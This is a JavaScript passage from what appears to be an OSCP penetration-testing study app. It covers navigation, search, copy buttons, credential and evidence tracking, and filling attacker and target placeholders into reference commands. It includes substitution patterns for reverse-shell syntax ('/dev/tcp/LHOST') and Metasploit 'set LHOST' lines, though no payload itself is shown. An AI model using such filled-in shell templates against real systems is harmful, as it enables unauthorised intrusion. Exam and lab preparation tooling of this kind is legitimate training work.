   setCopyStatus(anchor, ok, okText, failText) writes the outcome into one
   persistent <span class="copyStatus" role="status"> placed right after the
   anchor element (the button/cell that started the copy). The node is kept
   on the anchor, so a second copy from the same caller reuses it instead of
   stacking nodes; its text stays until the next copy from that caller, so a
   failure is still visible after the toast is gone. Success is reported
   too, so the node never shows a stale failure after a later good copy.
   Every copy path in the app reports through this helper, directly or via
   guardedCopyText's opts.statusEl. */
function setCopyStatus(anchor,ok,okText,failText){
 if(!anchor||!anchor.parentNode)return false;
 /* Inside a code block Copy and Raw share one status node pinned under
    the buttons — one node per button overlapped the other (19 Dec 2026). */
 const host=anchor.closest?anchor.closest('pre'):null;
 let n=host?host.__oscpCopyStatus:anchor.__oscpCopyStatus;
 if(!n||!n.isConnected){n=document.createElement('span');n.className='copyStatus';n.setAttribute('role','status');if(host){host.__oscpCopyStatus=n;host.appendChild(n)}else{anchor.__oscpCopyStatus=n;anchor.parentNode.insertBefore(n,anchor.nextSibling)}}
 n.textContent=ok?('✓ '+(okText||'Copied')):('✗ '+(failText||'Copy blocked — select text manually'));
 return !!ok;
}
/* 24 Dec 2026 backlog: derived views (untested credentials, evidence
   list) are tabs inside their data-home views. Old view ids alias to
   host + tab, so sidebar entries, search items and deep links land
   exactly where they did; wrappers still see the original id and run
   their renderers. */
function activateDerivedTab(panelId){
 const panel=document.getElementById(panelId);if(!panel)return;
 const host=panel.closest('.view');if(!host)return;
 host.querySelectorAll('[data-derived-tab]').forEach(b=>b.setAttribute('aria-selected',String(b.dataset.derivedTab===panelId)));
 ['credMatrixPanel','credUntestedPanel','reportMainPanel','reportEvidencePanel'].forEach(id=>{const el=document.getElementById(id);if(el&&host.contains(el))el.hidden=id!==panelId});
 if(panelId==='credUntestedPanel'&&typeof renderDebt==='function')renderDebt();
 if(panelId==='reportEvidencePanel'){if(typeof renderVaultSelectors==='function')renderVaultSelectors();if(typeof renderVault==='function')renderVault()}
}
$$('[data-derived-tab]').forEach(b=>b.onclick=()=>activateDerivedTab(b.dataset.derivedTab));
function switchView(id){
 if(id==='debtView'||id==='vaultView'){
  switchView(id==='debtView'?'credentialsView':'reportsView');
  activateDerivedTab(id==='debtView'?'credUntestedPanel':'reportEvidencePanel');
  $$('.navbtn').forEach(b=>b.classList.toggle('active',b.dataset.view===id));
  return;
 }
 if(id==='credentialsView')activateDerivedTab('credMatrixPanel');
 if(id==='reportsView')activateDerivedTab('reportMainPanel');
 $$('.view').forEach(v=>v.classList.toggle('active',v.id===id));const navs=$$('.navbtn').filter(b=>b.dataset.view===id);const canon=navs.find(b=>b===window.__lastNavBtn)||navs.find(b=>!b.dataset.openref)||navs[0];$$('.navbtn').forEach(b=>b.classList.toggle('active',b===canon));window.scrollTo({top:0,behavior:'auto'});if(id==='searchView') renderSearch($('#globalSearch').value);}
$$('.navbtn').forEach(b=>b.onclick=()=>{window.__lastNavBtn=b;const m=$('#topMoreMenu');if(m)m.open=false;try{window.OSCP_PROOF_BANK?.close?.()}catch(_){}switchView(b.dataset.view)});
/* 24 Dec 2026 broken-things audit: the Exam notes index modal existed in
   the template with tabs/filter but no JS ever wired its open buttons —
   both entry points were dead. Generated from the live search index:
   Services/ports = chapter 4 + port sections, Phases = grouped by hybrid
   section, Recent/pinned = pinned anchors + recent searches. */
(function(){
 const backdrop=$('#examIndexBackdrop');if(!backdrop)return;
 let tab='services';
 function rows(){
  const items=ensureSearchItems().filter(x=>x.kind==='detail');
  if(tab==='services')return items.filter(x=>/4\. Service|port/i.test(x.path+' '+x.title)&&!/online/i.test(x.source));
  if(tab==='phases')return items;
  const favs=(typeof favorites!=='undefined'?favorites:[]);
  return favs.map(a=>items.find(x=>x.anchor===a)||{title:a,anchor:a,path:'Pinned (section moved or removed)',source:'Pinned'});
 }
 function render(){
  const q=($('#examIndexFilter')?.value||'').trim().toLowerCase();
  let list=rows().filter(x=>!q||(x.title+' '+x.path).toLowerCase().includes(q));
  const stats=$('#examIndexStats'),box=$('#examIndexResults');
  if(tab==='recent'&&!list.length){stats.textContent='Nothing pinned yet — pin sections from search or the section bar.';box.replaceChildren();return}
  stats.textContent=list.length+' sections'+(q?' matching "'+q+'"':'');
  box.replaceChildren();let lastGroup='';
  if(!list.length){const d=document.createElement('div');d.className='muted';d.textContent='No sections match.';box.append(d)}
  for(const x of list.slice(0,400)){
   const group=tab==='phases'?(x.path.split(' › ')[1]||'Reference'):'';
   if(group&&group!==lastGroup){const h=document.createElement('h3');h.className='examIndexGroup';h.textContent=group;box.append(h);lastGroup=group}
   const b=document.createElement('button');b.className='btn examIndexRow';b.type='button';b.dataset.indexAnchor=x.anchor;
   const t1=document.createElement('span');t1.textContent=x.title;const t2=document.createElement('span');t2.className='tiny';t2.textContent=x.path;
   b.append(t1,t2);b.onclick=()=>{close();openRef(x.anchor)};box.append(b);
  }
 }
 function open(){backdrop.classList.add('open');render();setTimeout(()=>$('#examIndexFilter')?.focus(),30)}
 function close(){backdrop.classList.remove('open')}
 $('#examIndexOpen')?.addEventListener('click',open);window.OSCP_EXAM_INDEX={open,close};
 $('#serviceIndexOpen')?.addEventListener('click',open);
 $('#examIndexClose')?.addEventListener('click',close);
 backdrop.addEventListener('click',e=>{if(e.target===backdrop)close()});
 document.addEventListener('keydown',e=>{if(e.key==='Escape'&&backdrop.classList.contains('open'))close()});
 $$('[data-index-tab]').forEach(b=>b.onclick=()=>{tab=b.dataset.indexTab;$$('[data-index-tab]').forEach(x=>{x.classList.toggle('active',x===b);x.setAttribute('aria-selected',String(x===b))});render()});
 $('#examIndexFilter')?.addEventListener('input',render);
})();

/* #481: Ctrl/Cmd+K must not yank focus out of an open modal (Bank, Stuck,
   Palette, Index, Note) or out of another editable field. */
document.addEventListener('keydown',e=>{if((e.ctrlKey||e.metaKey)&&e.key.toLowerCase()==='k'){if(document.querySelector(window.OSCP_MODAL_SELECTOR||'.v26Backdrop.open, #examHelpBackdrop.open, #examBankModal.open, #quickNoteBackdrop.open, #examIndexBackdrop.open, #examResetModal.open'))return;if(e.target&&e.target!==$('#globalSearch')&&e.target.closest?.('input,textarea,select,[contenteditable]'))return;e.preventDefault();$('#globalSearch').focus();$('#globalSearch').select();}});
let searchInputTimer=0;
const SEARCH_INPUT_DEBOUNCE_MS=120;
function scheduleSearchInput(value){
 clearTimeout(searchInputTimer);
 const q=String(value||'');
 searchInputTimer=setTimeout(()=>{
  if(q.trim()){
   if($('#searchView').classList.contains('active'))renderSearch(q);
   else switchView('searchView');
  }else if($('#searchView').classList.contains('active'))renderSearch('');
 },SEARCH_INPUT_DEBOUNCE_MS);
}
$('#globalSearch').addEventListener('input',e=>scheduleSearchInput(e.target.value));
/* Design audit (views-b #96-#100): the Search view has its own visible input,
   kept in sync with the top-bar #globalSearch both ways. Typing in either
   filters through the same debounced renderSearch path; example chips fill
   the query; clear buttons empty both fields. */
function syncSearchInputs(q){const v=String(q||'');const view=$('#searchViewInput');if(view&&view.value!==v)view.value=v;const vc=$('#searchViewClear');if(vc)vc.hidden=!v;const gc=$('#globalSearchClear');if(gc)gc.hidden=!v}
function setSearchQuery(v,focusEl){clearTimeout(searchInputTimer);$('#globalSearch').value=v;syncSearchInputs(v);if($('#searchView').classList.contains('active'))renderSearch(v);else if(String(v).trim())switchView('searchView');if(focusEl)focusEl.focus()}
$('#globalSearch').addEventListener('input',e=>syncSearchInputs(e.target.value));
const searchViewInputEl=$('#searchViewInput');
if(searchViewInputEl){
 searchViewInputEl.addEventListener('input',e=>{const v=e.target.value;$('#globalSearch').value=v;syncSearchInputs(v);scheduleSearchInput(v)});
 searchViewInputEl.addEventListener('keydown',e=>{if(e.key==='Enter'){e.preventDefault();const q=searchViewInputEl.value.trim();if(q&&q!==window.__oscpRenderedQuery){clearTimeout(searchInputTimer);$('#globalSearch').value=q;renderSearch(q)}const first=$('#searchResults [data-open]');if(first)first.click()}});
}
const searchViewClearEl=$('#searchViewClear');if(searchViewClearEl)searchViewClearEl.onclick=()=>setSearchQuery('',searchViewInputEl);
const globalSearchClearEl=$('#globalSearchClear');if(globalSearchClearEl)globalSearchClearEl.onclick=()=>setSearchQuery('',$('#globalSearch'));
$$('[data-search-example]').forEach(b=>b.onclick=()=>setSearchQuery(b.dataset.searchExample,searchViewInputEl));
const toastActionEl=$('#toastAction');if(toastActionEl)toastActionEl.onclick=()=>{hideToast();switchView('sessionView')};
const toastDismissEl=$('#toastDismiss');if(toastDismissEl)toastDismissEl.onclick=()=>{const t=$('#toast');if(t?.classList.contains('toastWarn')){try{sessionStorage.setItem('oscp:backup-snoozed:v1',String(Date.now()))}catch(_){}}hideToast()}; /* dismiss = snooze for this session */

function normCore(s){if(window.OSCP_SEARCH_CORE?.norm)return window.OSCP_SEARCH_CORE.norm(s);return (s||'').toLowerCase().replace(/[^a-z0-9:_\-\[\]\.\/ ]+/g,' ').replace(/\s+/g,' ').trim()}
function fuzzyScore(item,q){if(window.OSCP_SEARCH_CORE?.fuzzyScore)return window.OSCP_SEARCH_CORE.fuzzyScore(item,q);q=normCore(q).trim();if(!q)return 0;const _t=q.split(/\s+/).filter(Boolean);if(_t.length>8)q=_t.slice(0,8).join(' ');const title=normCore(item.title),tags=normCore((item.tags||[]).join(' ')),body=normCore(item.text);let score=0;if(title===q)score+=100;if(tags.includes(q))score+=80;if(title.includes(q))score+=55;if(body.includes(q))score+=20;const toks=q.split(/\s+/).filter(Boolean);for(const t of toks){if(tags.includes(t))score+=25;if(title.includes(t))score+=18;if(body.includes(t))score+=5;}return score}
function esc(s){return window.OSCP_UTILS.escapeHtml(s)}
function validRecordId(v){return typeof v==='string'&&/^[A-Za-z0-9._:-]{1,160}$/.test(v)}
function plainRecord(v){return !!v&&typeof v==='object'&&!Array.isArray(v)}
async function resolveReferenceAnchor(anchor,timeout=12000){
 const direct=document.getElementById(anchor);if(direct)return direct;
 const deadline=Date.now()+Math.max(500,Number(timeout)||12000);
 while(Date.now()<deadline){
  const now=document.getElementById(anchor);if(now)return now;
  try{
   const api=window.OSCP_REFERENCE;
   if(api?.waitForAnchor){const el=await api.waitForAnchor(anchor,{timeout:Math.max(500,deadline-Date.now())});if(el)return el;if(api.error?.())break}
   else api?.start?.();
  }catch(_){}
  await new Promise(r=>setTimeout(r,40));
 }
 return document.getElementById(anchor);
}
function expandReferenceAncestors(el){
 const details=[];let cur=el;
 while(cur){if(cur.tagName==='DETAILS')details.push(cur);cur=cur.parentElement}
 details.reverse().forEach(d=>{d.open=true});
 /* 21 Dec 2026: h2 chapter jump opens its subsection details (user:
    "20. Online Resources" landed closed). Siblings until next h2. */
 if(el&&el.tagName==='H2'){let sib=el.nextElementSibling;
  while(sib&&sib.tagName!=='H2'){if(sib.tagName==='DETAILS'&&!sib.open){sib.open=true;details.push(sib)}sib=sib.nextElementSibling}}
 return details.length;
}
function openRef(anchor){
 /* #811/#812: fail fast on unknown anchors instead of a silent 12 s poll.
    The known set is the search index (same payload the anchor test checks)
    plus every id already in the main document. If the anchor lives inside
    one of the two AD iframe documents, deep-link into that view instead —
    openRef can never reach iframe ids from the main document. */
 try{
  const frameHit=(()=>{for(const id of ['bloodhoundAclView','adCommandsQuickRefView']){try{const f=document.getElementById(id)?.querySelector('iframe');if(f?.contentDocument?.getElementById(anchor))return id}catch(_){}}return ''})();
  if(frameHit){switchView(frameHit,{anchor});return Promise.resolve(true)}
  let known=null;try{if(window.OSCP_REFERENCE_READY)known=ensureSearchItems().map(x=>x.anchor)}catch(_){known=null}
  if(known&&!known.includes(anchor)&&!document.getElementById(anchor)){
   const msg='Reference section not found: '+anchor+' — check the anchor, or open BloodHound ACL / AD Commands for AD iframe sections.';
   toast(msg);try{const l=safeStoredArray('oscp_v16_attemptLedger');l.push({at:new Date().toISOString(),action:'openRef failed',target:anchor});safeStoreSet('oscp_v16_attemptLedger',JSON.stringify(l.slice(-50)))}catch(_){}try{window.OSCP_RUNTIME_DIAGNOSTICS?.record?.('openRef failed',anchor)}catch(_){} /* #906: failed jumps surface in Session diagnostics */ return Promise.resolve(false);
  }
 }catch(_){}
 switchView('referenceView');
 return resolveReferenceAnchor(anchor).then(el=>{
  if(!el){toast('Reference section could not be loaded: '+anchor);try{window.OSCP_RUNTIME_DIAGNOSTICS?.record?.('openRef failed',anchor)}catch(_){}return false}
  expandReferenceAncestors(el);
  const land=()=>{if(document.getElementById('referenceView')?.classList.contains('active'))el.scrollIntoView({behavior:'instant',block:'start'})};
  land();el.classList.add('highlight');setTimeout(()=>el.classList.remove('highlight'),1800);
  /* 24 Dec 2026 landing audit: chapters expanded above the target (and
     late layout) shifted the heading screens away after the first
     scroll. Re-land twice, only while the heading is off its mark. */
  [80,320].forEach(ms=>setTimeout(()=>{const top=el.getBoundingClientRect().top;if(top<0||top>420)land()},ms));
  const navBtn=$$('.navbtn').find(b=>b.dataset.openref===anchor);
  if(navBtn)$$('.navbtn').forEach(b=>b.classList.toggle('active',b===navBtn));
  return true;
 }).catch(e=>{console.error('[OSCP] openRef failed',anchor,e);toast('Reference navigation failed: '+anchor);try{window.OSCP_RUNTIME_DIAGNOSTICS?.record?.('openRef failed',anchor)}catch(_){}try{const l=safeStoredArray('oscp_v16_attemptLedger');l.push({at:new Date().toISOString(),action:'openRef failed',target:anchor});safeStoreSet('oscp_v16_attemptLedger',JSON.stringify(l.slice(-50)))}catch(_){}return false});
}


function saveSettings(){const persistent={...settings};delete persistent.PASSWORD;const prev=JSON.stringify(safeStoredJSON(STORE+'settings',null));const ok=safeStoreSet(STORE+'settings',JSON.stringify(persistent));renderPlaceholders();applyPlaceholders();if(!ok)toast('Settings save FAILED — browser storage unavailable');else if(JSON.stringify(persistent)!==prev)toast('Placeholders applied')}
const fields=[['TARGET','Target IP'],['LHOST','LHOST'],['LPORT','LPORT'],['DOMAIN','Domain'],['DC','DC hostname'],['DC_IP','DC IP'],['USERNAME','Username']];
function renderSettings(){ $('#settingsGrid').innerHTML=fields.map(([k,l])=>`<div class="field"><label>${l}</label><input data-setting="${k}" autocomplete="off" spellcheck="false" value="${esc(settings[k]||'')}"></div>`).join('');$$('[data-setting]').forEach(i=>i.oninput=()=>settings[i.dataset.setting]=i.value);$('#persistSecrets').checked=persistSecrets;}
function renderPlaceholders(){}
function substitute(raw){
 let s=String(raw??'');const m={TARGET:settings.TARGET,LHOST:settings.LHOST,LPORT:settings.LPORT,DOMAIN:settings.DOMAIN,DC:settings.DC,DC_IP:settings.DC_IP,USERNAME:settings.USERNAME};
 // Replace explicit value placeholders only. Never rewrite command keywords, shell // variable names (for example `export DOMAIN=...` / `set LHOST ...`), `%USERNAME%`,
 // or conceptual labels such as TARGET/DOMAIN in decision trees.
 /* R2-513: <IP> is prose, not a placeholder — the old list rewrote it inside
    explanatory text. $TARGET / TARGET_IP / <TARGET> still substitute. */
 const explicit=[[/\$TARGET_HOST\b|\$TARGET\b|\bTARGET_IP\b|<TARGET>/g,m.TARGET],[/\$IP\b/g,m.TARGET],[/\$LHOST\b|<LHOST>/g,m.LHOST],[/\$LPORT\b|<LPORT>/g,m.LPORT],[/\$DOMAIN\b|<DOMAIN>/g,m.DOMAIN],[/\$DC_IP\b|<DC_IP>/g,m.DC_IP],[/\$DC\b|<DC>/g,m.DC],[/\$USERNAME\b|<USERNAME>/g,m.USERNAME],[/\$USER\b/g,m.USERNAME],[/\$AUTH_USER\b/g,m.USERNAME],[/\$RHOST\b/g,m.TARGET]];
 for(const [re,v] of explicit)if(v)s=s.replace(re,v);
 // A few legacy snippets use bare placeholders as URL/UNC or payload values.
 // Replace only the value position so the surrounding command grammar stays intact.
 if(m.TARGET)s=s.replace(/(https?:\/\/)TARGET(?=[:/\s'\"]|$)/g,`$1${m.TARGET}`);
 if(m.LHOST){s=s.replace(/(https?:\/\/)LHOST(?=[:/\s'\"]|$)/g,`$1${m.LHOST}`).replace(/(\\\\)LHOST(?=[\\/])/g,`$1${m.LHOST}`).replace(/(\/dev\/tcp\/)LHOST(?=\/)/g,`$1${m.LHOST}`).replace(/\bLHOST=LHOST\b/g,`LHOST=${m.LHOST}`).replace(/\bset\s+LHOST\s+LHOST\b/gi,`set LHOST ${m.LHOST}`);}
 if(m.LPORT){s=s.replace(/\bLPORT=LPORT\b/g,`LPORT=${m.LPORT}`).replace(/\bset\s+LPORT\s+LPORT\b/gi,`set LPORT ${m.LPORT}`);}
 if(m.USERNAME)s=s.replace(/(-u\s+)(?:user)(\b)/g,`$1${m.USERNAME}$2`).replace(/DOMAIN\/user/g,(m.DOMAIN||'DOMAIN')+'/'+m.USERNAME);
 return s;}
let __prepareCodeQueued=false,__prepareCodeDirty=false;
function prepareCode(){
 /* R2-514: a call while a pump is running used to return early and strand the
    new blocks (queued stayed true, new blocks never processed). Record the
    dirty flag and restart with a fresh block list when the pump finishes. */
 if(__prepareCodeQueued){__prepareCodeDirty=true;return}
 __prepareCodeQueued=true;
 const blocks=[...document.querySelectorAll('#referenceRoot pre')];let i=0; /* document order; no rect-sort layout thrash (20 Dec audit) */
 /* R2-514: expose a ready count — TOTAL is the block list for this run,
    DONE advances each tick, so a stalled pump is visible (DONE < TOTAL)
    instead of a bare not-ready flag. */
 window.OSCP_CODE_BLOCKS_TOTAL=blocks.length;window.OSCP_CODE_BLOCKS_DONE=0;
 const pump=()=>{
  const end=Math.min(i+24,blocks.length);
  for(;i<end;i++){
   const pre=blocks[i];if(!pre.isConnected)continue; /* detached by a re-render — skip */
   const code=pre.querySelector('code');if(!code)continue;
   if(!code.dataset.raw)code.dataset.raw=code.textContent;
   renderRefCode(code);
   if(!pre.querySelector('.copybtn')){const b=document.createElement('button');b.type='button';b.className='copybtn noPrint';b.textContent='Copy';b.onclick=async()=>{if(pre.dataset.copyPlain==='true'){const ok=await copyText(code.textContent);setCopyStatus(b,ok,'Configuration copied','Copy blocked by browser — select text manually');toast(ok?'Configuration copied':'Copy blocked by browser — select text manually');return}await guardedCopyText(sanitizeUnicode(code.textContent),'Reference snippet',null,{allowPlaceholders:true,statusEl:b})};pre.appendChild(b);const rb=document.createElement('button');rb.type='button';rb.className='copybtn rawCopy noPrint';rb.textContent='Raw';rb.title='Copy the raw template, variables unfilled';rb.onclick=async()=>{const ok=await copyText(sanitizeUnicode(code.dataset.raw||''));setCopyStatus(rb,ok,'Raw template copied','Copy blocked by browser — select text manually');toast(ok?'Raw template copied (variables unfilled)':'Copy blocked by browser — select text manually')};pre.appendChild(rb)}
  }
  window.OSCP_CODE_BLOCKS_DONE=i;
  if(i<blocks.length)setTimeout(pump,0);else{__prepareCodeQueued=false;window.OSCP_CODE_BLOCKS_READY=true;/* Syntax rendering replaces code text nodes; if a find ran while the pump was still working, its marks inside code blocks were wiped — refresh the active find once decoration completes. */try{const q=window.OSCP_REFERENCE_FIND?.state?.().query;if(q)window.OSCP_REFERENCE_FIND.find(document.getElementById('refFindInput')?.value||q,{scroll:false})}catch(_){}if(__prepareCodeDirty){__prepareCodeDirty=false;prepareCode()}}
 };
 setTimeout(pump,0);
}
/* 19 Dec 2026 reference phase: filled values shown in place; any
   variable still unfilled is highlighted so a half-filled command is
   never copied silently. Copy uses textContent (filled); Raw button
   copies dataset.raw. $PASS/$PASSWORD are never filled (self-test:
   reference substitution must not inject a password) — they stay
   highlighted for manual entry. */
/* 20 Dec 2026 (user: syntax highlighting, top-3 improvements): a
   conservative display-only tokenizer for reference code blocks.
   Invariant: token texts concatenate back to the filled command
   byte-for-byte, so Copy (textContent) and Raw (dataset.raw) are
   unchanged; unfilled variables keep the yellow mark. Classes:
   tok-cmd command name, tok-flag flags/options, tok-str quoted
   strings, tok-com comments, tok-var shell variables, tok-num
   IPs/numbers, tok-op pipes/redirects. Anything unrecognised stays
   plain text — a missed highlight is fine, a wrong one is not. */
const UNFILLED_VAR_RE=/^\$(?:IP|TARGET_HOST|TARGET|RHOST|LHOST|LPORT|DOMAIN|DC_IP|DC|USERNAME|USER|AUTH_USER|AUTH_PASS|WEB_URL|INTERNAL_IP|BASE_DN|NTLMHASH|PASS|PASSWORD)\b/;
function syntaxTokens(text){
 const toks=[];let i=0,expectCmd=true,lineStart=true;
 const push=(cls,s)=>{if(s)toks.push([cls,s])};
 while(i<text.length){
  const rest=text.slice(i);let m;
  if(rest[0]==='\n'){push('',rest[0]);i++;expectCmd=true;lineStart=true;continue}
  if(lineStart&&/^[ \t]+/.test(rest)){m=/^[ \t]+/.exec(rest);push('',m[0]);i+=m[0].length;continue}
  if((lineStart||/[ \t]$/.test(text.slice(0,i)))&&rest[0]==='#'&&/^#(?:[ \t]|$|!)/.test(rest)){m=/^[^\n]*/.exec(rest);push('tok-com',m[0]);i+=m[0].length;expectCmd=false;lineStart=false;continue}
  if((m=UNFILLED_VAR_RE.exec(rest))){push('unfilledVar',m[0]);i+=m[0].length;expectCmd=false;lineStart=false;continue}
  if(rest[0]==="'"||rest[0]==='"'||rest[0]==='`'){
   const q=rest[0];let j=1;
   while(j<rest.length&&rest[j]!==q&&rest[j]!=='\n'){if(q!=='\''&&rest[j]==='\\')j++;j++}
   if(rest[j]===q)j++;
   push('tok-str',rest.slice(0,j));i+=j;expectCmd=false;lineStart=false;continue}
  if((m=/^\$\{[^}\n]*\}|^\$[A-Za-z_][A-Za-z0-9_]*(?::[A-Za-z_][A-Za-z0-9_]*)?|^%[A-Za-z_][A-Za-z0-9_]*%/.exec(rest))){push('tok-var',m[0]);i+=m[0].length;expectCmd=false;lineStart=false;continue}
  if((m=/^(?:&&|\|\||>>|2>>|2>|&>|\||;|>|<)/.exec(rest))){push('tok-op',m[0]);i+=m[0].length;expectCmd=/^(?:&&|\|\||\||;)$/.test(m[0]);lineStart=false;continue}
  if((m=/^\$\(/.exec(rest))){push('tok-op',m[0]);i+=m[0].length;expectCmd=true;lineStart=false;continue}
  if((m=/^https?:\/\/[^\s'"$]+/.exec(rest))){push('tok-str',m[0]);i+=m[0].length;expectCmd=false;lineStart=false;continue}
  if(!expectCmd&&(m=/^--[A-Za-z][A-Za-z0-9-]*/.exec(rest))){push('tok-flag',m[0]);i+=m[0].length;lineStart=false;continue}
  if(!expectCmd&&(m=/^-[A-Za-z][A-Za-z0-9]*/.exec(rest))&&/[ \t]$/.test(text.slice(0,i))){push('tok-flag',m[0]);i+=m[0].length;lineStart=false;continue}
  if(!expectCmd&&(m=/^\/[A-Za-z][A-Za-z0-9_-]*(?=[: \t]|$)/.exec(rest))&&/[ \t]$/.test(text.slice(0,i))){push('tok-flag',m[0]);i+=m[0].length;lineStart=false;continue}
  if((m=/^\b\d{1,3}(?:\.\d{1,3}){3}(?::\d{1,5})?\b/.exec(rest))){push('tok-num',m[0]);i+=m[0].length;expectCmd=false;lineStart=false;continue}
  if(expectCmd&&(m=/^(?:[A-Za-z]:\\|\.{0,2}[\\/])?[A-Za-z0-9_][A-Za-z0-9_.\\/-]*/.exec(rest))){
   push('tok-cmd',m[0]);i+=m[0].length;lineStart=false;
   expectCmd=/^(?:sudo|doas|xargs|env|time|command|nice|proxychains4?|rlwrap)$/i.test(m[0]);continue}
  m=/^[^\s'"`$#|;&<>]+/.exec(rest)||/^\s+/.exec(rest)||/^./.exec(rest);
  push('',m[0]);i+=m[0].length;if(!/^\s+$/.test(m[0]))expectCmd=false;lineStart=false;
 }
 return toks;
}
function renderRefCode(code){const filled=substitute(code.dataset.raw||'');if(code.dataset.filledCache===filled&&code.dataset.syntaxDone==='1')return;code.dataset.filledCache=filled;code.dataset.syntaxDone='1';code.replaceChildren(...syntaxTokens(filled).map(([cls,s])=>{if(!cls)return document.createTextNode(s);const el=document.createElement(cls==='unfilledVar'?'mark':'span');el.className=cls;el.textContent=s;return el}))}
function applyPlaceholders(){ $$('#referenceRoot pre code').forEach(code=>{if(code.dataset.raw)renderRefCode(code)});}

function applySecretPersistence(want){persistSecrets=!!want;safeStoreSet(STORE+'persistSecrets',persistSecrets?'1':'0');saveTargets();if(typeof saveOps==='function')saveOps();return persistSecrets}
$('#saveSettings').onclick=saveSettings;$('#persistSecrets').onchange=e=>{const want=!!e.target.checked;if(want&&!confirm('Persist secrets in this browser?\n\nThis stores target/credential secret fields as plaintext in localStorage on this profile. Prefer session-only secrets unless you explicitly accept that risk.')){e.target.checked=false;return}applySecretPersistence(want);toast(want?'Secret persistence enabled — plaintext localStorage risk accepted':'Secret persistence disabled — saved target and credential secret fields scrubbed')};
function resetSettingsOnly(){
 if(!confirm('Reset placeholder/settings only? Targets, credentials, evidence, reports and recovery snapshots will be kept. Secret persistence will be disabled.'))return;
 settings={...defaultSettings};settings.PASSWORD='';
 applySecretPersistence(false);
 
 const persistent={...settings};delete persistent.PASSWORD;safeStoreSet(STORE+'settings',JSON.stringify(persistent));
 renderSettings();renderPlaceholders();applyPlaceholders();
 toast('Settings reset — exam data kept');
}
$('#resetSettingsOnly').onclick=resetSettingsOnly;

const statusKeys=[['tcp','Full TCP'],['udp','Useful UDP'],['web','Web/vhost'],['creds','Creds tested'],['foothold','Foothold'],['local','local.txt'],['privesc','PrivEsc'],['proof','proof.txt']];
/* Target export is bound later by the current secret-free export layer. */




const evidence=['Target IP/hostname recorded','Exact vuln/misconfiguration recorded','Exact commands recorded','Exploit modifications saved','Credentials + source recorded','local.txt from original location','Local flag submitted','Local screenshot has proof + IP','PrivEsc reasoning recorded','root/SYSTEM confirmed','proof.txt from original location','Proof flag submitted','Proof screenshot has proof + IP','Pivot/routes recorded','Steps reproducible without memory'];
function makeEvidenceTemplate(){return `============================================================\nTARGET\n============================================================\nIP: ${settings.TARGET||'TARGET'}\nHOSTNAME:\nOS / ROLE:\nDOMAIN: ${settings.DOMAIN||''}\n\nENUMERATION\nTCP PORTS:\nUDP PORTS:\nHOSTNAMES / VHOSTS:\nEXACT VERSIONS:\nINTERNAL SERVICES:\n\nCREDENTIALS\nUSER:\nSECRET TYPE:\nSOURCE:\nVALIDATED ON:\nACCESS GAINED:\n\nFOOTHOLD\nVECTOR:\nPREREQUISITES VALIDATED:\nEXACT COMMANDS:\nINITIAL USER:\nLOCAL.TXT:\nSCREENSHOT:\n\nPRIVILEGE ESCALATION\nVECTOR:\nWHY IT WORKS:\nVALIDATION:\nEXPLOIT COMMANDS:\nROOT / SYSTEM CONFIRMED:\nPROOF.TXT:\nSCREENSHOT:\n\nPIVOT / LATERAL\nROUTES:\nTUNNEL:\nNEW HOSTS:\nNEW CREDS:\n\nNEXT 3 ACTIONS\n1.\n2.\n3.\n`}

$('#collapseDetails').onclick=()=>$$('#referenceRoot details,#refReaderToc details').forEach(d=>d.open=false);$('#expandDetails').onclick=()=>$$('#referenceRoot details,#refReaderToc details').forEach(d=>d.open=true);
/* 19 Dec 2026: single warm Parchment look only (user removed the 3 theme
   modes); no theme toggle exists anywhere in the app. */


/* ===== V7 Operations Layer ===== */
window.__OSCP_CORE_STAGE__='v7';
const V7_SERVICES=['SMB','WINRM','RDP','SSH','MSSQL','LDAP','KERBEROS','WEB'];
const V7_MATRIX_STATES=['untested','valid','admin','failed','blocked','inconclusive']; /* #76: inconclusive = tested but the result could not be decided; still counts as debt */
const V7_SIGNALS=[
 ['web','Web surface','[WEB:ENUM]'],['creds','Credential discovered','[CREDS:FANOUT]'],['linux-shell','Linux shell','[LINUX:TREE]'],['windows-shell','Windows shell','[WIN:TREE]'],['domain-creds','Domain credentials','[AD:FLOW]'],['sudo','sudo clue','[LINUX:SUDO]'],['suid','SUID/custom binary','[LINUX:SUID]'],['systemd','cron/systemd','[LINUX:SYSTEMD]'],['container','Docker/LXC/NFS','[LINUX:CONTAINER]'],['seimp','SeImpersonate','[WIN:SEIMPERSONATE]'],['service','Windows service','[WIN:SERVICE]'],['task','Scheduled task','[WIN:TASK]'],['dpapi','DPAPI/credential store','[WIN:DPAPI]'],['bloodhound','BloodHound edge','[AD:ACL]'],['adcs','AD CS clue','[AD:ADCS]'],['internal','Internal subnet/service','[PIVOT:FLOW]'],['local-proof','local.txt obtained','[EVIDENCE:PACKET]'],['proof','proof.txt obtained','[EVIDENCE:PACKET]']
];
const V7_EVIDENCE=[['enumRecorded','Enumeration recorded'],['footholdRecorded','Foothold/vector recorded'],['commandsRecorded','Exact commands recorded'],['localRead','local.txt read at original location'],['localSubmitted','local flag submitted'],['localScreenshot','Local screenshot has proof + IP'],['privescRecorded','PrivEsc reasoning recorded'],['proofRead','proof.txt read at original location'],['proofSubmitted','proof flag submitted'],['proofScreenshot','Proof screenshot has proof + IP'],['reproducible','Steps reproducible without memory']];

let activeTargetId=safeStoreGet(STORE+'activeTarget','')||'';
let credentials=safeStoredArray(STORE+'credentials');
let sessionCredentialSecrets={};
let sessionOnlyCredIds=new Set(); // Roast #477 (2 Dec 2026): same as sessionOnlyTargetIds, for credential secrets; saveOps() must not re-persist them.
let favorites=safeStoredArray(STORE+'favorites');
let preflightData=safeStoredJSON(STORE+'preflight',null);
let reportDebounce=null;

function upgradeTarget(t){
 t=plainRecord(t)?t:{};
 t.status=plainRecord(t.status)?t.status:{};
 t.next=Array.isArray(t.next)?t.next.slice(0,3).map(v=>String(v??'')):['','',''];while(t.next.length<3)t.next.push('');
 t.signals=Array.isArray(t.signals)?t.signals.map(v=>String(v??'')).filter(Boolean):[];
 t.findings=Array.isArray(t.findings)?t.findings.filter(plainRecord):[];
 t.path=Array.isArray(t.path)?t.path.filter(plainRecord):[];
 t.evidence=plainRecord(t.evidence)?t.evidence:{};
 t.stage=typeof t.stage==='string'&&t.stage?t.stage:'enumeration';
 t.confidence=typeof t.confidence==='string'&&t.confidence?t.confidence:'unconfirmed';
 const reportDefaults={title:'',foothold:'',privesc:'',commands:'',screens:'',remediation:'',reviewNeeded:false,controlPanelObjectives:''};t.report=plainRecord(t.report)?{...reportDefaults,...t.report}:reportDefaults;
